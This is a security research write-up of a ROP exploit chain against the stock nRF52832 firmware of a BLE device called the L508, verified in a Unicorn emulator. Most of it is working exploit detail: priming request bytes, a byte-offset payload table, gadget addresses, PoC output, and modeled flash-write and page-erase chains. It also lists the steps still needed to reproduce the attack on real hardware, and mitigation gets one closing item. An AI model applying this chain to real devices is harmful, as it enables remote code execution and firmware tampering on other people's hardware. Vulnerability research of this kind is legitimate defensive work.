# L508 nRF52832 — Q 0x26 overflow to real-code ROP / code execution (corrected)

**Classification:** Offline static analysis + Unicorn emulation proof of code
execution. Strictly offline: no BLE, no hardware and no live device were
accessed. The stock firmware is unmodified. All chain instructions are real
application flash bytes from
`stock_firmware/nrf52/L508_NRF52832_S313_APP.bin` loaded at `0x26000`.

**Artifacts:**
- `tools/poc_nrf_rop.py` — reproducible Unicorn 2.1.4 harness (corrected)
- `tools/poc_nrf_q26.py`, `docs/nrf52-security-and-dfu/NRF_Q26_OVERFLOW_POC.md` — prior overflow /
  LR-overwrite validation (this note builds on them)
- `decompilation/nrf52/{thumb.txt,L508.c,functions.tsv}`

**Correction note:** an earlier version of this note used a synthetic Q 0x25
response-builder invocation and an absolute stack address (`r4=0x20007840`)
to enter a `ldm.w` dispatch gadget. Both assumptions are invalid under the
real firmware paths; that chain has been withdrawn. This document describes
the corrected, real-code-constrained chain. See §3 for the invalidation proof.

---

## 1. Result in one paragraph

The `Q 0x26` `chunk_len=256` overflow still controls saved `r4` and saved
`LR` of `FUN_0002ff48` with bytes `response[5..8]` and `response[9..12]`.
Every real invocation of the response builder `FUN_000339e4` is preceded by
`FUN_0003020c`/`FUN_000301d8`, which zeroes the 0xff-byte response buffer and
sets `response[7]`; Q 0x25 does not invoke the response builder at all. Only
Q 0x22 node 1 yields full four-byte saved-LR control (`response[9..12] =
node_info[2..5]`). Its response necessarily makes `response[5]` end in low
nibble `3`, so saved `r4` is unaligned (`0x20006813`), but it points into the
fixed controlled Q 0x26 `DATA_AREA` at `0x20006804`, not into the stack. A
real unaligned-safe single-LDR gadget at `0x294de` loads a call descriptor
from that fixed BSS address and calls real `FUN_0002e30c`, whose unbounded
`block_copy` overwrites its own saved LR and writes a ROP chain relative to
its caller SP. The chain uses `pop {r0,r1,r2,r3,r4,pc}` at `0x2efce` and the
write-and-branch gadget at `0x30cc2` to write a marker at `0x20006a00` and
enter the real app loop at `0x3380c` (`nop ; b 0x3380c`). The chain is
independent of the absolute stack pointer and is verified at two different
stack tops (`0x20009600` near the real initial MSP `0x20009688`, and the older
modeled `0x20007900`).

---

## 2. Real request/response flow that constrains priming

### 2.1 Response buffer lifecycle

The response buffer is at `0x2000741e` (`DAT_00030238`). Relevant real code:

- `main` calls `FUN_00030240` (`0x30240`), which zeroes the request buffer
  (`0x20007320`, `0xfe` bytes) and the response buffer (`0x2000741e`, `0xff`
  bytes), and registers `0x339e5` (Thumb pointer to `FUN_000339e4`) as a timer
  callback on the timer object whose pointer is stored at `0x35138`
  (`[0x35138] = 0x20007300`).
- `FUN_0003020c` (`0x3020c`) does:
  `clear_bytes(0x2000741e, 0xff); response[7] = status;`
  then `timer_start(0x20007300, 0x10, 0)`.
- `FUN_000301d8` (`0x301d8`) does the same clear/status then
  `timer_start(0x20007300, 0x666, 0)`.
- `FUN_000339e4` (`0x339e4`) is the timer callback. It copies `request[0..6]`
  into `response[0..6]`, applies the command-specific branch, sends the
  response via `FUN_0002f17c`, then clears `request[0..0xfd]` to zero. It does
  **not** clear the response buffer itself because every real caller is
  preceded by `0x3020c` or `0x301d8`.

Therefore response bytes from a previous response cannot survive into a later
response-builder invocation: the 0xff-byte clear runs first.

### 2.2 Q 0x22 node 1 — the only source of full saved-PC control

`FUN_00030280` (`0x30280`) copies the BLE payload to `0x20007320` and
dispatches on `request[1]`:

- Q 0x22 with `request[4] == 1` calls `FUN_00030464(0)`, which sets pending
  request byte `0x20003816 = 0`. It does **not** clear the response buffer or
  start the response timer.
- The MG 0x00 request (`pending=0 -> FUN_0002fe78`) is sent to the AT32.
- When the AT32 type-0 response frame arrives, `dispatch_uart_frame`
  (`0x304fc`) takes branch 0 at `0x3053e`: calls `FUN_00030360` (`0x30360`)
  to copy 10 bytes from `frame[5..14]` to `node_info` at `0x200067f0`, then
  calls real `FUN_0003020c(0)` — clearing `response[0..0xfe]` to zero, setting
  `response[7] = 0`, and starting the 16-tick timer.
- The timer invokes `FUN_000339e4`. Its Q 0x22 node-1 branch (`0x33a86`) calls
  `FUN_000303dc` to copy node_info to its stack, then writes:
  `response[8..16] = [node[0], node[2], node[3], node[4], node[5],
  node[6], node[7], node[8], 0]`.

The branch condition is `request[4] == 1 && (request[5] & 0xf) == 3`
(`0x33a86`/`0x33a88`). `request[5]` is copied into `response[5]` at entry,
and node_info[2..5] go to `response[9..12]`:

- `response[5] = request[5]` → low nibble must be `3`; choose `request[5] =
  0x13`.
- `response[6] = request[6]`; choose `0x68`.
- `response[7] = 0` (from the real `0x3020c(0)` clear/status step).
- `response[8] = node[0]`; choose `0x20`.
- `response[9..12] = node[2..5]`; choose `pack("<I", 0x000294df)`.

This gives `response[5..8] = 0x20006813` (saved r4) and
`response[9..12] = 0x000294df` (saved LR/PC). The saved r4 address is
unaligned (`...3`), but fixed in `DATA_AREA`, not on the stack.

The exact Q 0x22 request used is:

```
51 22 05 00 01 13 68
```

The real request handler only checks `request[4] == 1`; the response builder
only checks `(request[5] & 0xf) == 3`. The non-standard high nibble `0x1` in
`request[5]` is accepted by both code paths (live BLE protocol acceptance is
an inferred/hardware-test item, not emulated).

### 2.3 Q 0x25 — why the old priming is invalid

1. The old synthetic Q 0x25 used `request[4]=0, request[5]=0x40,
   request[6]=0x78`. In real code, Q 0x25 (`0x302dc`) first calls
   `FUN_00030430` (`0x30430`), which requires `request[4] == 1` **and**
   `request[5] == 0x33` (both high and low nibbles equal 3). The old request
   fails and takes `0x3020c(3)`, clearing the response buffer, setting
   `response[7]=3`, and starting the timer. The subsequent Q 0x25 response
   has `response[5..8] = 40 78 03 00` (`r4=0x00037840`, not RAM) and
   `response[9..12]=0` (`saved LR=0`).
2. A valid Q 0x25 (`request[4]=1, request[5]=0x33`) passes `0x30430`, runs
   `0x303bc` (parses fields into `0x20003808`), then `0x30464(3)` sets
   pending request 3. `send_pending_request` maps pending 3 to
   `FUN_0002ffc8` (`0x2ffc8`), which sends MG 0x0e and clears `CHUNK_HDR` /
   next buffer. It never invokes `FUN_000339e4`.
3. Even if a Q 0x25 response builder were forced through the real
   `0x3020c` clear path, `0x339e4`'s Q 0x25 branch (`0x33acc`) only sets
   `response[2]=4,response[3]=0`; `response[8..16]` remain zero from the
   clear, so `saved r4` high bytes are zero (`r4` not in RAM) and saved LR is
   zero.

There is no real response sequence that refreshes `response[5..6]` aligned
while preserving the Q 0x22 `response[8..16]` bytes.

---

## 3. Corrected chain: fixed BSS descriptor + unaligned-safe gadget

### 3.1 Why no stack address is needed

Q 0x26 copies from `request+11 = 0x2000732b`. For `chunk_len=256`, the last
8 bytes of `DATA_AREA` come from the response-buffer over-read:

- `data[248..251] = response[5..8]` → saved `r4`
- `data[252..255] = response[9..12]` → saved `LR`

`r4` can be made `0x20006813 = DATA_AREA + 0x0f` via the Q 0x22 request above.
That address is fixed BSS and controlled by Q 0x26 data at `DATA_AREA[0x0f]`,
which is `request[26]`. The first-stage gadget uses only unaligned-safe
single-word/halfword/byte loads from `r4`, never `ldm.w`.

### 3.2 Stage 1 — gadget at `0x294de`

`0x294de` is inside `dispatch_scheduled_events` and decodes as:

```
000294de  ldrb  r2,[r4,#0x0]
000294e0  ldrh  r1,[r4,#0x2]
000294e2  ldr   r0,[r4,#0xc]
000294e4  ldr   r3,[r4,#0x8]
000294e6  mla   r0,r2,r1,r0
000294ea  add.w r1,r3,r2,lsl #0x3
000294ee  ldr.w r2,[r3,r2,lsl #0x3]   ; single LDR, not LDM
000294f2  ldrh  r1,[r1,#0x4]
000294f4  blx   r2
```

With `r4 = 0x20006813` and controlled `DATA_AREA` bytes:

- `[P+0] = 0` (`a=0`), `[P+2] = 0` (`b=0`)
- `[P+8] = 0x20006840` (`d`, aligned target/length table in DATA_AREA)
- `[P+0xc] = 0x2000677f` (`c`, fixed stage-2 source pointer)

Execution computes `r0 = c` (because `a=0`), `r1 = d`, loads
`r2 = [d] = 0x0002e30d` (Thumb bit set) and `r1 = [d+4] = 0x0140`, then
`blx r2` calls `FUN_0002e30c(0x2000677f, 0x140, ...)`.

### 3.3 Stage 2 — `FUN_0002e30c` stack copy and ROP chain

`FUN_0002e30c` (`0x2e30c`) at entry `SP = S` performs
`push {r4,lr}; mov r4,r1; sub sp,#0x108;` then
`block_copy(sp+3, r0, r1)` = `block_copy(S-0x10d, 0x2000677f, 0x140)`.

Source offset → destination mapping:

| Source offset | Source address | Destination | Meaning |
|---|---|---|---|
| 261 (`0x105`) | `0x20006884` = `DATA_AREA[0x80]` | `S-8` | saved r4 of `FUN_0002e30c` |
| 265 (`0x109`) | `0x20006888` = `DATA_AREA[0x84]` | `S-4` | saved LR → `0x0002efcf` (pop gadget) |
| 269 (`0x10d`) | `0x2000688c` = `DATA_AREA[0x88]` | `S` | ROP chain at caller SP |

`FUN_0002e30c` then calls `FUN_0002f14c` (outbound transport, stubbed in the
harness) and its epilogue `add sp,#0x108; pop {r4,pc}` loads `r4` from
`DATA_AREA[0x80]`, `PC = 0x0002efcf` (Thumb `0x2efce`), and leaves `SP = S`.
The copy is entirely SP-relative; only fixed RAM addresses appear in the
source pointer and payload.

### 3.4 Stage 3 — ROP marker + safe loop

At `0x2efce`: `pop {r0,r1,r2,r3,r4,pc}` loads six words from `S`, which are
the six words at `DATA_AREA[0x88..0x9f]` = `request[147..170]`:

- `r0 = 0x20006a00` (marker address)
- `r1 = 0x200068a4` (fixed controlled slot `DATA_AREA[0xa0]` holding loop target)
- `r2 = 0`, `r3 = 0`, `r4 = 0`
- `PC = 0x00030cc3` (Thumb `0x30cc2`)

At `0x30cc2`:

```
str  r1,[r0]     ; [0x20006a00] = 0x200068a4   (marker write)
ldr  r3,[r1]     ; r3 = [0x200068a4] = 0x0003380d
mov  r1,r2
bx   r3          ; -> 0x3380c (real app loop: nop ; b 0x3380c)
```

The loop slot `DATA_AREA[0xa0]` is `request[171..174] = 0x0003380d`.

### 3.5 Real flash gadgets / functions used

| Address | Where | Instructions / role |
|---|---|---|
| `0x000294de` | `dispatch_scheduled_events` + `0x16` | unaligned-safe single LDR/LDRH descriptor load, `blx r2` |
| `0x0002e30c` | `FUN_0002e30c` | `push {r4,lr}; sub sp,#0x108; block_copy(sp+3,r0,r1); ... add sp,#0x108; pop {r4,pc}` |
| `0x00026464` | `block_copy` | real byte-wise copy used for unaligned destination |
| `0x0002efce` | inside `FUN_0002efa0` | `pop {r0,r1,r2,r3,r4,pc}` |
| `0x00030cc2` | inside `FUN_00030cbe` | `str r1,[r0]; ldr r3,[r1]; mov r1,r2; bx r3` |
| `0x0003380c` | inside `FUN_000337b8` | `nop ; b 0x3380c` real infinite loop |
| `0x0003020c` | `FUN_0003020c` | clears response 0xff, sets `response[7]`, starts timer |
| `0x00030280` | `FUN_00030280` | BLE request parser/copier |
| `0x00030390` | `FUN_00030390` | Q 0x26 chunk copy with unchecked 16-bit length |
| `0x0002ff48` | `FUN_0002ff48` | MG 0x04 frame builder; stack overflow |
| `0x000339e4` | `FUN_000339e4` | response builder |
| `0x00030430` | `FUN_00030430` | node selector check: `req[4]==1 && req[5]==0x33` |
| `0x000304fc` | `dispatch_uart_frame` | AT32 type 0 → `0x30360` node copy + `0x3020c(0)` |
| `0x00030360` | `FUN_00030360` | copies `frame[5..14]` to `node_info` |
| `0x000303bc` | Q 0x25 parser | parses Q 0x25 request fields |
| `0x0002ffc8` | MG 0x0e builder | pending request 3 output; does not use response buffer |
| `0x00032e64` | `FUN_00032e0c` | `svc #0x29` (flash write) — modeled SVC demo only |
| `0x00032e6e` | `FUN_00032e0c` | `svc #0x28` (page erase) — modeled SVC demo only |

---

## 4. Exact chain layout

### 4.1 Q 0x22 priming request (`0x20007320`)

```
offset 0..6: 51 22 05 00 01 13 68
  req[0]=0x51 'Q', req[1]=0x22, req[2..3]=0x0005
  req[4]=0x01 (node 1), req[5]=0x13 (low nibble 3), req[6]=0x68
```

After `0x3020c(0)` + `0x339e4` with modeled node info
`20 00 df 94 02 00 00 00 00 00`, response bytes `[0..16]` are:

```
51 22 0d 00 01 13 68 00 20 df 94 02 00 00 00 00 00
```

- `response[5..8] = 13 68 00 20` → saved `r4 = 0x20006813`
- `response[9..12] = df 94 02 00` → saved `LR = 0x000294df`

### 4.2 Q 0x26 request (`0x20007320`, 0xfe bytes; data source starts at req[11])

| Request offsets | Value | Meaning |
|---|---|---|
| 0..10 | `51 26 0b 01 01 33 00 00 01 00 01` | Q 0x26 header; `req[4]=1, req[5]=0x33` passes `0x30430`; pkt_idx `0x0100`; chunk_len `0x0100` (256) |
| 26 | `0x00` | `DATA_AREA[0x0f]` = `P[0]` = `a=0` |
| 28..29 | `0x0000` | `DATA_AREA[0x11]` = `P[2]` = `b=0` (unused since `a=0`) |
| 34..37 | `0x20006840` | `DATA_AREA[0x17]` = `P[8]` = `d` target/len table pointer |
| 38..41 | `0x2000677f` | `DATA_AREA[0x1b]` = `P[0xc]` = `c` stage-2 source pointer |
| 71..74 | `0x0002e30d` | `DATA_AREA[0x3c]` = `[d]` target (`FUN_0002e30c | 1` Thumb) |
| 75..76 | `0x0140` | `DATA_AREA[0x40]` = `[d+4]` stage-2 copy length (320) |
| 139..142 | `0x00000000` | `DATA_AREA[0x80]` = stage-2 saved r4 (unused) |
| 143..146 | `0x0002efcf` | `DATA_AREA[0x84]` = stage-2 saved LR → `0x2efce` pop gadget |
| 147..150 | `0x20006a00` | `DATA_AREA[0x88]` = ROP `r0` marker address |
| 151..154 | `0x200068a4` | `DATA_AREA[0x8c]` = ROP `r1` loop-slot address |
| 155..158 | `0` | ROP `r2` |
| 159..162 | `0` | ROP `r3` |
| 163..166 | `0` | ROP `r4` |
| 167..170 | `0x00030cc3` | ROP `PC` write-and-jump gadget |
| 171..174 | `0x0003380d` | `DATA_AREA[0xa0]` = loop target at fixed slot `0x200068a4` |

`DATA_AREA[248..255]` is not from request bytes; it is the Q 0x26 over-read
of `response[5..12]`, giving saved r4/LR above.

### 4.3 Post-overflow state

After `FUN_0002ff48`'s epilogue `pop {r4,pc}`:

- `r4 = 0x20006813`
- `PC = 0x000294de` (Thumb bit set via `0x000294df`)
- `SP = S` = actual entry SP of `FUN_0002ff48` (unknown absolute value; not
  used by the chain)
- `DATA_AREA[0x0f..0xa3]` remains attacker-controlled fixed BSS

---

## 5. Harness methodology and assertions

`tools/poc_nrf_rop.py` uses Unicorn 2.1.4 with real app code loaded at
`0x26000` and maps the full 64 KiB nRF52832 RAM (`0x20000000..0x2000ffff`).

Directly emulated real code:
- `FUN_00030280` for the Q 0x22 request and Q 0x26 request (including node
  check `FUN_00030430`, Q 0x25 parse/rejection, chunk copy `FUN_00030390`);
- `dispatch_uart_frame` `0x304fc` type-0 path → `FUN_00030360` node copy →
  real `FUN_0003020c(0)` clear/status/timer call → `FUN_000339e4` response
  builder (including its post-send `REQ_BUF` clear);
- `FUN_0002ff48` frame builder / stack overflow;
- `0x294de` descriptor gadget, `FUN_0002e30c` stack copy, `block_copy`,
  `0x2efce` pop gadget, `0x30cc2` write/branch, `0x3380c` loop.

Modeled/stubbed boundaries (labelled in output):
- outbound transport sends `0x2fb84`, `0x2f14c`, `0x2f17c` return immediately;
- `timer_start` `0x295c4` records the call `(timer=0x20007300, ticks=0x10)`
  and returns success, instead of running SoftDevice timers;
- `FUN_0002e66c` (`0x2e66c`, pending-request state helper) returns immediately;
- the AT32 type-0 response frame carrying the 10-byte node info is modeled by
  writing `frame[5..14]` into `0x20007000` and running the real dispatcher;
- SVC 0x29/0x28 demos hook the instruction site and fabricate success.

Assertions include:
- real `0x3020c` zeroes even a deliberately dirtied response buffer and sets
  `response[7]=0`; Q 0x22 response is exactly
  `51 22 0d 00 01 13 68 00 20 df 94 02 00 00 00 00 00`;
- Q 0x26 handler sets pending=4, `chunk_len=256`, `pkt_idx=0x0100`, counter=256,
  and `DATA_AREA[248..255] == response[5..12]`;
- `FUN_0002ff48` epilogue reaches `0x294de` with `r4=0x20006813` and
  `PC=0x000294df`;
- trace contains `0x294de`, `0x2e30c`, `0x26464`, `0x2efce`, `0x30cc2`,
  `0x3380c`;
- marker `[0x20006a00] == 0x200068a4`, slot `[0x200068a4] == 0x0003380d`,
  and the terminal loop remains at `0x3380c`;
- the same chain succeeds with entry `S=0x20009600` and `S=0x20007900`, and
  the payload contains neither `0x20007900` nor `0x20007840`;
- old Q 0x25 request is rejected/clears response and yields invalid saved
  r4/LR; valid Q 0x25 queues pending 3 and never starts the response timer.

---

## 6. Reproduce

```sh
.venv-emu/bin/python tools/poc_nrf_rop.py
```

Observed output (deterministic, offline):

```text
poc_nrf_rop.py — offline Unicorn ROP proof, L508 app 0.116 (base 0x26000)
app binary: stock_firmware/nrf52/L508_NRF52832_S313_APP.bin (63196 bytes)

==============================================================================
A. REAL-CODE ROP PROOF (stock app 0.116, no firmware modified)
==============================================================================
  Q22 real path: 0x3020c cleared response, status=0; builder -> response[5..8]=0x20006813, response[9..12]=0x000294df
  Q26 node check + chunk copy: pending=4, chunk_len=256, pkt_idx=0x0100
  frame builder epilogue -> r4=0x20006813, PC=0x000294df, SP=0x20009600 (modeled)
  fixed descriptor P @ 0x20006813 (DATA_AREA+0x0f): a=0, d=0x20006840, c=0x2000677f
  target/len table @ 0x20006840: target=0x0002e30d len=0x140
  first gadget 0x000294de -> FUN_0002e30c (0x0002e30c) -> pop 0x0002efce -> write/jump 0x00030cc2 -> loop 0x0003380c
  marker 0x20006a00 = 0x200068a4; slot 0x200068a4 = 0x0003380d
  real-code trace hits: 0x000294de, 0x0002e30c, 0x00026464, 0x0002efce, 0x00030cc2, 0x0003380c
  modeled stubs called: MODEL FUN_0002e66c (pending-request state), MODEL FUN_0002f17c (BLE response send), MODEL FUN_0002e66c (pending-request state), MODEL FUN_0002fb84 (MG frame send), MODEL FUN_0002f14c (AT/W send)
  stack independence: identical result with S=0x20009600 and S=0x20007900; payload contains no absolute stack address
  (r4 points to fixed Q26 DATA_AREA 0x20006813, not to a stack buffer)

==============================================================================
B. WHY THE OLD Q 0x25 PRIMING IS INVALID (real code constraints)
==============================================================================
  old Q25 req[4]=0,req[5]=0x40,req[6]=0x78:
    fails FUN_00030430 -> 0x3020c(3): response cleared to 0, status=3, timer started
    after builder: response[5..8]=40 78 03 00 (r4=0x00037840), response[9..12]=0 (saved LR=0)
    => not aligned 0x20007840 and Q22 saved LR is destroyed
  valid Q25 req[4]=1,req[5]=0x33,req[6]=0x78:
    handler queues pending=3 -> 0x2ffc8 (MG 0x0e); model timer count=0
    even forced clear+builder: response[5..8]=33 78 00 00 (r4=0x00007833, not RAM), response[9..12]=0
    => Q25 cannot refresh aligned r4 while preserving Q22 saved LR

==============================================================================
C. MODELED SoftDevice SVC CHAINS (boundary stubbed, NOT real S313)
==============================================================================
  SVC 0x29 flash write @ app page 0x26000
    dst=0x26000 src=0x200068c0 len=1 word
    modeled SVC #0x29 args: r0=0x00026000 r1=0x200068c0 r2=0x00000001 src_word=0xdeadbeef
    -> hook reports success (r0=0) and transfers to safe loop 0x0003380c
    NOTE: no SoftDevice executed; this is a modeled SVC boundary only.
  SVC 0x28 page erase @ app page 0x26000 (page 0x26)
    page=0x26 (0x26000)
    modeled SVC #0x28 args: r0=0x00000026 r1=0x00000000 r2=0x00000000
    -> hook reports success (r0=0) and transfers to safe loop 0x0003380c
    NOTE: no SoftDevice executed; this is a modeled SVC boundary only.

==============================================================================
All assertions passed.
==============================================================================
```

---

## 7. Modeled SVC chains (separate, clearly labeled)

Using the same corrected overflow and `0x294de` descriptor, the stage-2 blob
can instead set the pop-gadget `PC` to the real instruction sites `0x32e64`
(`svc #0x29`) or `0x32e6e` (`svc #0x28`):

- **Flash-write demo:** pop chain sets `r0=0x00026000`, `r1=0x200068c0`
  (fixed `DATA_AREA` slot `[0x200068c0]=0xDEADBEEF`), `r2=1`, and
  `PC=0x32e65` (Thumb `0x32e64`). The hook records `svc #0x29` with those
  args, reports success, and jumps to the safe loop.
- **Page-erase demo:** pop chain sets `r0=0x26`, `r1=0`, `r2=0`, and
  `PC=0x32e6f` (Thumb `0x32e6e`). The hook records `svc #0x28` with
  `r0=0x26`, reports success, and jumps to the safe loop.

**These SVC results are modeled only.** No S313 SoftDevice code was executed;
the hook intercepts before the `svc` instruction and fabricates success.

---

## 8. Confirmed vs inferred

| Statement | Status | Basis |
|---|---|---|
| Every real `0x339e4` invocation is preceded by `0x3020c`/`0x301d8` response-buffer clear+status | **Confirmed offline** | Disassembly + emulated `0x3020c` clear of dirtied buffer, timer callback registration via `0x30240`/`0x35138` |
| Q 0x25 old synthetic request fails `0x30430` and clears response with status 3 | **Confirmed offline** | Real `0x30280` + `0x3020c` emulation; subsequent `0x339e4` response has invalid r4/LR |
| Valid Q 0x25 queues pending 3 and does not invoke `0x339e4` | **Confirmed offline** | Real `0x30280` emulation; pending=3, timer_starts=0; `send_pending_request` pending 3 → `0x2ffc8` |
| Only Q 0x22 node 1 gives arbitrary saved LR (`response[9..12]=node[2..5]`) | **Confirmed offline** | Real `0x339e4` emulation after real `0x3020c` clear |
| Saved r4 unaligned `0x20006813` works with real single-LDR/LDRH gadget `0x294de` | **Confirmed offline** | Real bytes emulated in Unicorn on Cortex-M4 model; no `ldm.w` on unaligned base |
| `0x294de` calls `FUN_0002e30c` with fixed-RAM descriptor; stage-2 copy writes saved LR and caller-SP chain | **Confirmed offline** | Real `0x294de`/`0x2e30c`/`0x26464` emulated; trace + marker assertions |
| Chain is stack-address independent | **Confirmed offline for modeled stacks** | Identical result with `S=0x20009600` and `S=0x20007900`; payload has no absolute stack addresses; `r4` points to fixed BSS |
| ROP chain writes marker and reaches real `0x3380c` loop | **Confirmed offline** | Real trace `0x2efce`, `0x30cc2`, `0x3380c`; marker/slot assertions |
| AT32 type-0 response and node info source | **Modeled** | Offline fake frame written to `0x20007000`; real dispatcher and node-copy function executed |
| Q 0x22 `req[5]=0x13`, `req[6]=0x68` accepted by BLE stack/protocol | **Inferred/offline only** | Real handler and response builder accept them; no live BLE test |
| `FUN_0002e66c`, `timer_start`, outbound transport calls | **Modeled/stubbed** | Return immediately / record timer call; do not alter exploited stack in proof |
| Marker/slot addresses are free scratch on real hardware | **Modeled** | Chosen in offline RAM; `0x200068a4` is inside controlled Q26 data area, `0x20006a00` may overlap live BSS |
| SVC 0x29/0x28 numbers and flash write/erase at app page `0x26000` | **Modeled only** | Hook records args and returns success; no S313 SoftDevice executed |
| Full chain executes on a physical L508 | **Not demonstrated** | Offline emulation only; no hardware/BLE access in this task |

---

## 9. Remaining constraints / questions for hardware validation

1. **Node-info source:** Q 0x22 node 1 requires node info at `0x200067f0`
   with `node[0]=0x20` and `node[2..5]=0x000294df` (the `0x294de` gadget).
   The offline harness models the AT32 type-0 response frame supplying these
   bytes. On hardware this needs control of the AT32 node-info source (custom
   AT32 node info / AT 0x00 path `FUN_00030360`) or an equivalent way to set
   node info.
2. **Q 0x22 request bytes:** `req[5]=0x13` and `req[6]=0x68` are accepted by
   the real nRF handler/response branch but differ from the documented
   `01 03 00` body; verify the BLE framing/AT32 side does not reject or
   rewrite these bytes before `FUN_00030280`.
3. **Response timing/persistence:** verify on hardware that the Q 0x22
   response is still the most recent response when the Q 0x26 chunk copy runs
   (no intervening command clears the response buffer), and that Q 0x26 reads
   the data area before any other path overwrites it.
4. **Scratch addresses:** `0x20006a00` (marker) and `0x200068a4` (loop slot)
   are chosen in offline RAM; choose actual unused RAM on hardware or use
   controlled Q26 data area slots as done for the loop target.
5. **SVC/SoftDevice:** confirm S313 supports the same `svc 0x29`/`svc 0x28`
   numbering and permits writes/erases in the app region; confirm BPROT/ACL
   and bootloader CRC/GPREGRET2 behavior as listed in `NRF_Q26_OVERFLOW_POC.md`.
6. **Mitigation:** the same fixes recommended in `NRF_Q26_OVERFLOW_POC.md`
   (bound `chunk_len`, bound the frame copy to 248 bytes, clear both buffers,
   add stack canaries) eliminate this chain.
